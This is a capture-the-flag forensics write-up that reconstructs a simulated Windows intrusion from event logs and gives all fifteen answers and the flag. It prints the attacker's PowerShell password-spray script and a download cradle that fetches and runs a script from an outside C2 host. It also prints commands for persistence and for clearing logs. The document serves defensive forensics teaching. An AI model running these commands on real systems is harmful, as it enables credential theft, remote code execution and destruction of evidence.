# The Case — AlphaCTF 2026 Forensics Writeup

> **Spoiler warning.** This writeup contains the full solution and the flag.
> If the CTF is still running, stop reading now and come back later.

**Challenge:** The Case  
**Category:** Forensics  
**Author:** graychi  
**Points:** 436  
**Artifact:** `artifacts.zip` from the challenge Mega link  
**Case server:** `nc 5.182.33.151 7777`  
**Flag:** `Alphactf{Gr8_J0b_YoU_S0lV3d_The_C4s3_<:)}`

---

## TL;DR

A workstation called **DESKTOP‑9H6ND5Q** was compromised. The attacker:

1. Hijacked the built‑in scheduled task `\MicrosoftEdgeUpdateTaskMachineUA` to launch `cmd.exe` as `graychi`.
2. Ran `C:\ProgramData\Updates\svccheck.ps1`, a local password spray against `graychi`.
3. Found the password **`bawhoosh`** on the 34th (last) attempt, after 33 failures.
4. Beaconed to **`185.220.101.47:8080`** and pulled `http://185.220.101.47:8080/gate.php/update.ps1`.
5. Created the local admin **`svc_backup`** with password **`NoGameNoLife123##`**.
6. Added three persistence mechanisms: task `SystemUpdateTask`, service `WinDefendUpd`, and Run‑key value `OneDriveSync`.
7. Staged `C:\ProgramData\Updates\backup.tar` for exfiltration.
8. Cleared several event logs and rebooted the machine.

The case server asked 15 questions. All 15 answers and the final flag are below.

---

## 1. Getting the logs out of Mega

The challenge linked a Mega file, and `megatools` was not installed. Mega links are
client‑side encrypted, so a plain `wget` only downloads ciphertext. I used Mega's
HTTP API directly and did the decryption in Python.

The important parts of a Mega file link are:

```text
https://mega.nz/file/<file-id>#<key>
```

The key is base64url. For a file link it decodes to 32 bytes, which Mega treats as
eight big‑endian 32‑bit words. The AES key is the XOR of the first four words with
the last four, and the CTR counter is built from words 4 and 5:

```python
file_key = base64url_to_a32(key)
k  = (file_key[0] ^ file_key[4], file_key[1] ^ file_key[5],
      file_key[2] ^ file_key[6], file_key[3] ^ file_key[7])
iv = file_key[4:6] + (0, 0)          # high 64 bits of the CTR counter
```

The file metadata (`at`) is AES‑CBC encrypted with the same XOR key; the file
contents are AES‑128‑CTR encrypted with `k` and the counter above. Once the API
returned the download URL, I decrypted the stream on the fly and wrote the zip.

Result:

```text
artifacts.zip   987,117 bytes
sha256          0822d53ecb4ee82e6da8207bf9f91fe60e06c1bfa107b2bff6a9a2ced1c8c8b5
365 .evtx files 49,795,072 bytes uncompressed
```

Most of the 365 files were empty channel stubs. The ones that mattered were
`Security.evtx`, `System.evtx`, `Microsoft-Windows-PowerShell%4Operational.evtx`,
`Windows PowerShell.evtx`, and
`Microsoft-Windows-TaskScheduler%4Operational.evtx`.

One timestamp note: the EVTX `SystemTime` values are UTC. The zip entries are
stamped `09:18`, which suggests the workstation was on UTC+1, so the incident was
at **09:18 local / 08:18 UTC** on 2026‑12‑10. I use UTC below.

---

## 2. First look: a Security log with only 173 events

I parsed every record into JSON lines with `python-evtx` (file, timestamp, event
ID, provider, channel, record ID, `EventData`, `UserData`). That produced about
**14,665 events**, which is small enough to work with but noisy enough that a
timeline alone is not enough.

The first surprise was `Security.evtx`: it contained only **173 events**, all
between `2026-12-10 08:18:05` and `08:18:26` UTC. A normal workstation Security
log does not look like that. The oldest event was **1102**, “The audit log was
cleared”, and the subject was `graychi`.

That set the scene: the attacker had already cleared the log and we were looking
at the small window that survived.

Useful counts in that window:

| Event ID | Meaning | Count |
|---|---|---:|
| 4625 | failed logon | 33 |
| 4776 | credential validation | 34 |
| 4688 | process creation | 30 |
| 4689 | process exit | 40 |
| 4624 | successful logon | 4 |
| 4720 | user account created | 1 |
| 4698 | scheduled task created | 1 |
| 4697 | service installed | 1 |
| 4657 | registry value modified | 1 |
| 1102 | Security log cleared | 1 |

The rest of the story lived in System, PowerShell Operational, the classic
Windows PowerShell log, and Task Scheduler.

---

## 3. The timeline

The EVTX timestamps below are UTC. Local time was UTC+1, so add one hour if you
are reading the workstation’s wall clock.

| Time (UTC) | What happened |
|---|---|
| 08:18:05.148 | `wevtutil cl "Microsoft-Windows-TaskScheduler/Operational"` |
| 08:18:05.161 | `wevtutil cl "System"` |
| 08:18:05.172 | `wevtutil cl "Security"` |
| 08:18:05.175 | Security **1102** — log cleared by `graychi` |
| 08:18:05.185 | `powershell.exe -NoProfile -ExecutionPolicy Bypass -File C:\ProgramData\Updates\svccheck.ps1` |
| 08:18:06.283 | PowerShell **4104** — full `svccheck.ps1` script block logged |
| 08:18:06.634 | `csc.exe` compiles the `LogonUser` P/Invoke wrapper for `Add-Type` |
| 08:18:06.869 | First **4625** failed logon |
| 08:18:13.566 | **4776** success (`0x0`) for `graychi` |
| 08:18:13.567 | **4624** logon type **3**, process `powershell.exe`, logon ID `0x4b4db` |
| 08:18:13.618 | Encoded PowerShell beacon starts |
| 08:18:14.347 | **4104** — decoded C2 cradle: `http://185.220.101.47:8080/gate.php/update.ps1` |
| 08:18:14.758 | `whoami /all` |
| 08:18:14.817 | `net user` |
| 08:18:14.836 | `net localgroup administrators` |
| 08:18:14.852 | `systeminfo` |
| 08:18:19.433 | `ipconfig /all` |
| 08:18:19.447 | `tasklist` |
| 08:18:19.598 | PowerShell `New-LocalUser` + `Add-LocalGroupMember` |
| 08:18:20.342 | **4104** — `svc_backup` creation command |
| 08:18:21.340 | **4720** — `svc_backup` created |
| 08:18:21.373 | **4732** — `svc_backup` added to `Administrators` |
| 08:18:21.397 | `schtasks /Create /TN "SystemUpdateTask" ...` |
| 08:18:21.415 | Task Scheduler **106/140** — `\SystemUpdateTask` registered |
| 08:18:21.421 | `sc create WinDefendUpd binPath= "C:\ProgramData\Updates\svc.exe -k netsvc" ...` |
| 08:18:21.424 | System **7045** — service `Windows Defender Update` installed |
| 08:18:21.426 | Security **4697** — service `WinDefendUpd` installed |
| 08:18:21.430 | `reg add "HKCU\...\Run" /v OneDriveSync ...` |
| 08:18:21.435 | Security **4657** — `OneDriveSync` Run value set |
| 08:18:21.442 | `tar.exe -cf C:\ProgramData\Updates\backup.tar -C C:\ProgramData\Updates\exfil .` |
| 08:18:21.455 | `wevtutil cl "Application"` |
| 08:18:21.463 | `wevtutil cl "Windows PowerShell"` |
| 08:18:21.478 | `shutdown /s /t 5 /f` |
| 08:18:21.487 | System **1074** — shutdown initiated by `graychi` |
| 08:18:21.493 | Task Scheduler **201/102** — `\MicrosoftEdgeUpdateTaskMachineUA` action `cmd.exe` completed as `graychi` |
| 08:18:26.659 | Security **1100** — event log service stopped |

The whole hands‑on‑keyboard portion lasted about **16 seconds**. That is a nice
reminder of how fast a scripted intrusion can move.

---

## 4. The password spray: 33 failures and one `bawhoosh`

PowerShell Operational was **not** cleared, and Event ID **4104** gave up the full
script:

```powershell
$ErrorActionPreference='SilentlyContinue'
Add-Type -TypeDefinition 'using System;using System.Runtime.InteropServices;public class Native{[DllImport("advapi32.dll",SetLastError=true)]public static extern bool LogonUser(string user,string domain,string pass,int type,int prov,out IntPtr token);}'
$target='graychi'
$hostname=$env:COMPUTERNAME
$wordlist=@('Summer2023','Password1','Welcome1','P@ssw0rd','graychi123','Autumn2024','Qwerty123','admin','letmein','Passw0rd!','Spring2024','Winter2024','Company123','Changeme1','Dragon2024','Hunter2024','Baseball1','Monkey123','Football1','Shadow2024','Master123','Trustno1','Sunshine1','Welcome123','Summer2024','Liverpool1','Superman1','Iloveyou1','Ranger2024','Cheese123','Pokemon99','Jordan23','Access123','bawhoosh')
foreach($guess in $wordlist){
  $tok=[IntPtr]::Zero
  if([Native]::LogonUser($target,$hostname,$guess,3,0,[ref]$tok)){ $found=$guess; break }
  Start-Sleep -Milliseconds 200
}
```

It is a local password spray against `graychi`. `LogonUser` uses logon type `3`
(network logon), the script sleeps 200 ms after each failure, and it stops on the
first success.

The Security log matches the script exactly:

- **34** `4776` credential‑validation events.
- **33** `4625` failures, all `0xC000006A` (bad password).
- One `4776` with status `0x0`.
- One `4624` type 3 immediately after.

The wordlist has 34 entries. Only the first 33 failed, so the successful guess was
the 34th and last word:

```text
bawhoosh
```

The timing confirms it too: the last failure is at `08:18:13.363`, the loop sleeps
200 ms, and the successful logon lands at `08:18:13.567`.

That answers questions 1–4.

---

## 5. The encoded PowerShell beacon

Right after the successful logon, a second PowerShell process appeared:

```text
powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand JABjADIAPQAnAGgAdAB0AHAA...
```

Decoding the base64 gives the download cradle:

```powershell
$c2='http://185.220.101.47:8080/gate.php/update.ps1';
try{
  $r=[Net.HttpWebRequest]::Create($c2);
  $r.Timeout=3000;
  $r.UserAgent='Mozilla/5.0 (Windows NT 10.0; Win64; x64)';
  $d=(New-Object IO.StreamReader($r.GetResponse().GetResponseStream())).ReadToEnd();
  Invoke-Expression $d
}catch{}
```

So:

- **C2:** `185.220.101.47:8080`
- **URL:** `http://185.220.101.47:8080/gate.php/update.ps1`
- **User‑Agent:** `Mozilla/5.0 (Windows NT 10.0; Win64; x64)`

PowerShell 4104 logged the decoded block a fraction of a second later, which is
why the payload was recoverable even though the classic PowerShell log was later
cleared. That answers questions 5–7.

---

## 6. Discovery and the rogue account

After the beacon, the operator ran a short discovery burst:

```text
whoami /all
net user
net localgroup administrators
systeminfo
ipconfig /all
tasklist
```

Then PowerShell created a new local account and added it to the local
Administrators group:

```powershell
$null = New-LocalUser -Name 'svc_backup' `
  -Password (ConvertTo-SecureString 'NoGameNoLife123##' -AsPlainText -Force) `
  -FullName 'Backup Service' `
  -Description 'System backup service' `
  -AccountNeverExpires -PasswordNeverExpires

Add-LocalGroupMember -Group 'Administrators' -Member 'svc_backup'
```

Security events line up cleanly:

```text
4720  A user account was created             -> svc_backup
4722  A user account was enabled
4738  A user account was changed
4724  An attempt was made to reset password
4732  A member was added to a local group    -> Administrators
```

Answers 8–10: `svc_backup`, `NoGameNoLife123##`, `Administrators`.

---

## 7. Three persistence mechanisms

### 7.1 Scheduled task

```text
schtasks /Create /TN "SystemUpdateTask" \
  /TR "powershell.exe -NoProfile -WindowStyle Hidden -File C:\ProgramData\Updates\msupdate.ps1" \
  /SC MINUTE /MO 30 /RU SYSTEM /RL HIGHEST /F
```

The 4698 task XML confirms:

- Task name: `\SystemUpdateTask`
- Trigger: every **30 minutes** (`PT30M`)
- Principal: `S-1-5-18` (SYSTEM)
- Run level: `HighestAvailable`
- Action: `powershell.exe -NoProfile -WindowStyle Hidden -File C:\ProgramData\Updates\msupdate.ps1`

### 7.2 Fake Windows Defender service

```text
sc create WinDefendUpd binPath= "C:\ProgramData\Updates\svc.exe -k netsvc" \
  start= auto DisplayName= "Windows Defender Update"
```

- Service name: `WinDefendUpd`
- Display name: `Windows Defender Update`
- Binary: `C:\ProgramData\Updates\svc.exe -k netsvc`
- Start type: automatic
- Account: `LocalSystem`

This is a classic masquerade: the name sounds like a Defender update service, but
the binary is in `C:\ProgramData\Updates\`.

### 7.3 Run key

```text
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" \
  /v OneDriveSync /t REG_SZ \
  /d "powershell.exe -NoProfile -w hidden -File C:\ProgramData\Updates\msupdate.ps1" /f
```

- Key: `HKCU\Software\Microsoft\Windows\CurrentVersion\Run`
- Value name: `OneDriveSync`
- Value: the same hidden PowerShell one‑liner pointing at `msupdate.ps1`

Answers 11–13: `SystemUpdateTask`, `WinDefendUpd` (or `Windows Defender Update`),
`OneDriveSync`.

---

## 8. Exfiltration and covering the tracks

The last commands were:

```text
tar.exe -cf "C:\ProgramData\Updates\backup.tar" \
  -C "C:\ProgramData\Updates\exfil" .

wevtutil cl "Application"
wevtutil cl "Windows PowerShell"

shutdown /s /t 5 /f
```

The staged archive was:

```text
C:\ProgramData\Updates\backup.tar
```

The attacker cleared the classic `Windows PowerShell` log but **missed**
`Microsoft-Windows-PowerShell/Operational`. That is why the 4104 script blocks —
including the password spray and the decoded beacon — were still there.

Answers 14–15: `Microsoft-Windows-PowerShell/Operational`, `backup.tar`.

---

## 9. The clearing that did not clear everything

One of the nicer parts of this challenge was that the classic
`Windows PowerShell.evtx` had been cleared, but the records were still partly
recoverable from chunk slack/unallocated space.

I used the Rust‑backed `evtx` Python package with `recover_records=True`:

```python
from evtx import PyEvtxParser

p = PyEvtxParser("Windows PowerShell.evtx", recover_records=True, skip_errors=True)
for record in p.records_json():
    if record["recovered"]:
        print(record["timestamp"], record["event_record_id"], record["data"])
```

That recovered **31** pre‑clear records from the classic PowerShell log, including:

- the engine start/stop events for the encoded‑command PowerShell;
- the `New-LocalUser` / `Add-LocalGroupMember` command;
- the parameter binding that contained the plaintext `NoGameNoLife123##` password.

I also recovered additional System and Application records (54 and 19
respectively). `Security.evtx` had no recoverable pre‑clear records — the old
chunk had been overwritten.

This was a good reminder that “the log was cleared” is not the same as “the
evidence is gone”.

---

## 10. The piece that is easy to miss: the hijacked Edge task

The Security log showed `cmd.exe` as the parent of the attack commands, but the
`cmd.exe` process itself predates the Security log clear, so its 4688 record was
gone. What remained was in Task Scheduler:

```text
[08:18:21.493] EID 201
TaskName:     \MicrosoftEdgeUpdateTaskMachineUA
ActionName:   cmd.exe
ResultCode:   0
EnginePID:    2424

[08:18:21.493] EID 102
TaskName:     \MicrosoftEdgeUpdateTaskMachineUA
UserContext:  DESKTOP-9H6ND5Q\graychi
```

A normal Microsoft Edge Update task runs `MicrosoftEdgeUpdate.exe`, not
`cmd.exe`. The task’s start event was lost when the attacker cleared the Task
Scheduler log at 08:18:05, but the completion event survived.

Putting that together with the process tree — all of the attack commands had
`cmd.exe` as their parent and ran as `graychi` — the most likely story is that the
attacker hijacked the built‑in `\MicrosoftEdgeUpdateTaskMachineUA` task to launch
a `cmd.exe` script. That is the missing “how did the first command start?” link.

It was not one of the 15 questions, but it is worth calling out because it makes
the whole chain coherent.

---

## 11. The case server, and the token detour

Eventually the investigation was done and the only thing left was the case
server:

```text
nc 5.182.33.151 7777
```

It asks for a **team token**. This turned into its own little side quest, so I am
including it because “what I tried” is part of the story.

- I first assumed the token was the CTF platform’s login token from the
  `https://ctf.alphabit.club/login?token=...` URL. The server rejected it.
- I logged into the platform API and found that the `teamToken` value is
  regenerated on every `/users/me` call. I tried the v1 and v2 team tokens, and a
  session bearer token. All rejected.
- I tried the related Hmph challenge flag and its inner text. Rejected. Hmph is a
  separate Amcache challenge; its artifact (`svc_telemetry.exe`) was a fun detour,
  but it was not the case token.
- I tried the obvious values from the incident: hostname, user, C2 IP, task name,
  service name, passwords, and a few challenge‑name variants. All rejected.
- After a handful of wrong answers the server rate‑limited the source IP for
  about three minutes: `[BLOCKED] Too many wrong answers`. That was the signal to
  stop guessing.

The correct per‑team token was supplied separately by the team (it is not
included here, obviously). Once it was entered, the server accepted it
immediately and asked the 15 questions.

Lesson learned: when a challenge service asks for a “team token”, it may be a
dedicated credential issued for that service, not the CTF platform login link.
Ask the team/organizers; do not spray tokens at it. The rate limit is there for a
reason.

---

## 12. The 15 questions and answers

| # | Question | Answer |
|---|---|---|
| 1 | Which account did the attacker’s password‑spray tool target? | `graychi` |
| 2 | How many failed logon events (4625) were recorded? | `33` |
| 3 | What logon type did the spray attempts use? | `3` |
| 4 | What plaintext password did the spray recover? | `bawhoosh` |
| 5 | What is the attacker’s C2 server? | `185.220.101.47:8080` |
| 6 | What full URL did the encoded PowerShell beacon to? | `http://185.220.101.47:8080/gate.php/update.ps1` |
| 7 | What User‑Agent did the beacon use? | `Mozilla/5.0 (Windows NT 10.0; Win64; x64)` |
| 8 | What rogue local account was created for persistence? | `svc_backup` |
| 9 | What password was set on that rogue account? | `NoGameNoLife123##` |
| 10 | What privileged group was it added to? | `Administrators` |
| 11 | Name the malicious scheduled task. | `SystemUpdateTask` |
| 12 | Name the malicious service (service name or display name). | `WinDefendUpd` |
| 13 | What Run‑key value name was used for persistence? | `OneDriveSync` |
| 14 | Which PowerShell log did the attacker fail to clear? | `Microsoft-Windows-PowerShell/Operational` |
| 15 | What archive filename was staged for exfiltration? | `backup.tar` |

Server response:

```text
Score: 15/15
All correct! Here is your flag:

    Alphactf{Gr8_J0b_YoU_S0lV3d_The_C4s3_<:)}
```

---

## 13. IOCs

```text
Host:                  DESKTOP-9H6ND5Q
Target account:        graychi
Recovered password:    bawhoosh

C2:                    185.220.101.47:8080
C2 URL:                http://185.220.101.47:8080/gate.php/update.ps1
Beacon User-Agent:     Mozilla/5.0 (Windows NT 10.0; Win64; x64)

Rogue account:         svc_backup
Rogue password:        NoGameNoLife123##
Rogue group:           Administrators

Scheduled task:        \SystemUpdateTask
Task script:           C:\ProgramData\Updates\msupdate.ps1
Task trigger:          every 30 minutes, SYSTEM, highest privileges

Service name:          WinDefendUpd
Service display name:  Windows Defender Update
Service binary:        C:\ProgramData\Updates\svc.exe -k netsvc
Service start:         automatic, LocalSystem

Run key:               HKCU\Software\Microsoft\Windows\CurrentVersion\Run
Run value:             OneDriveSync
Run data:              powershell.exe -NoProfile -w hidden -File C:\ProgramData\Updates\msupdate.ps1

Staged archive:        C:\ProgramData\Updates\backup.tar
Staging directory:     C:\ProgramData\Updates\exfil

Hijacked task:         \MicrosoftEdgeUpdateTaskMachineUA (action: cmd.exe)
```

---

## 14. MITRE ATT&CK mapping

| Technique | ID | Evidence |
|---|---|---|
| Password Guessing | T1110.001 | `svccheck.ps1` / `LogonUser`, 33 × 4625 |
| PowerShell | T1059.001 | 4104 script blocks, encoded command |
| Windows Command Shell | T1059.003 | `cmd.exe` parent for the attack commands |
| Ingress Tool Transfer | T1105 | `gate.php/update.ps1` download cradle |
| System Information Discovery | T1082 | `systeminfo` |
| System Owner/User Discovery | T1033 | `whoami /all`, `net user` |
| Permission Groups Discovery | T1069.001 | `net localgroup administrators` |
| System Network Configuration Discovery | T1016 | `ipconfig /all` |
| Process Discovery | T1057 | `tasklist` |
| Create Local Account | T1136.001 | `svc_backup` (4720) |
| Account Manipulation | T1098 | added to `Administrators` (4732) |
| Scheduled Task/Job | T1053.005 | `SystemUpdateTask` (4698) |
| Create or Modify System Process: Windows Service | T1543.003 | `WinDefendUpd` (4697/7045) |
| Registry Run Keys / Startup Folder | T1547.001 | `OneDriveSync` (4657) |
| Archive via Utility | T1560.001 | `tar.exe` → `backup.tar` |
| Clear Windows Event Logs | T1070.001 | `wevtutil cl` (1102/104) |
| System Shutdown/Reboot | T1529 | `shutdown /s /t 5 /f` (1074) |
| Masquerading: Match Legitimate Name or Location | T1036.005 | fake “Windows Defender Update” service |
| Masquerading: Masquerade Task or Service | T1036.004 | hijacked Edge update task / fake service name |

---

## 15. What I took away from this one

1. **A short Security log is a finding, not a dead end.** Event 1102 tells you
   exactly why the history is missing. Follow the `wevtutil cl` trail.

2. **Check both PowerShell logs.** The attacker cleared `Windows PowerShell` but
   forgot `Microsoft-Windows-PowerShell/Operational`. That one channel gave up the
   password spray, the beacon, and the account creation command.

3. **Cleared does not mean gone.** The `recover_records=True` pass on the classic
   PowerShell log recovered the pre‑clear commands, including the plaintext
   password in the parameter binding.

4. **Count, don’t guess, the password.** 34 wordlist entries, 33 failures, one
   success: the successful guess had to be the last word. The 200 ms sleep in the
   script made the timestamp math line up perfectly.

5. **The process tree matters.** The `cmd.exe` parent was the clue that led back
   to the surviving Task Scheduler completion event for the hijacked Edge task.

6. **Do not brute‑force access tokens.** The case server token was a dedicated
   credential, not the platform login token. The rate limit was a clear “stop and
   ask” signal.

7. **Write the timeline early.** Sixteen seconds of activity produced a lot of
   events; having a sorted table made the story much easier to reconstruct.

---

## Appendix: reproducing the analysis

Extract the zip:

```bash
7z x artifacts.zip -o logs
```

Parse EVTX to JSON lines with `python-evtx`:

```python
from Evtx.Evtx import Evtx
import xml.etree.ElementTree as ET

NS = "{http://schemas.microsoft.com/win/2004/08/events/event}"

with Evtx("Security.evtx") as log:
    for rec in log.records():
        root = ET.fromstring(rec.xml())
        system = root.find(NS + "System")
        tc = system.find(NS + "TimeCreated")
        print(
            tc.get("SystemTime"),
            system.findtext(NS + "EventID"),
            system.findtext(NS + "Channel"),
        )
```

Recover records from cleared chunks with the Rust‑backed `evtx` package:

```python
from evtx import PyEvtxParser

p = PyEvtxParser("Windows PowerShell.evtx", recover_records=True, skip_errors=True)
for r in p.records_json():
    if r["recovered"]:
        print(r["timestamp"], r["event_record_id"], r["data"])
```

Parse the related Amcache side quest (not required for The Case):

```python
from Registry import Registry

reg = Registry.Registry("Amcache.hve")
# walk Root\InventoryApplicationFile and look at Name / LowerCaseLongPath / FileId
```

Search the parsed JSONL for the interesting strings:

```bash
grep -iE "svccheck|msupdate|svc_backup|NoGameNoLife|OneDriveSync|backup.tar|wevtutil|gate.php" events.jsonl
```

---

*Writeup by a very tired forensics player. If you spot something I could have
done faster, I would love to hear it.*
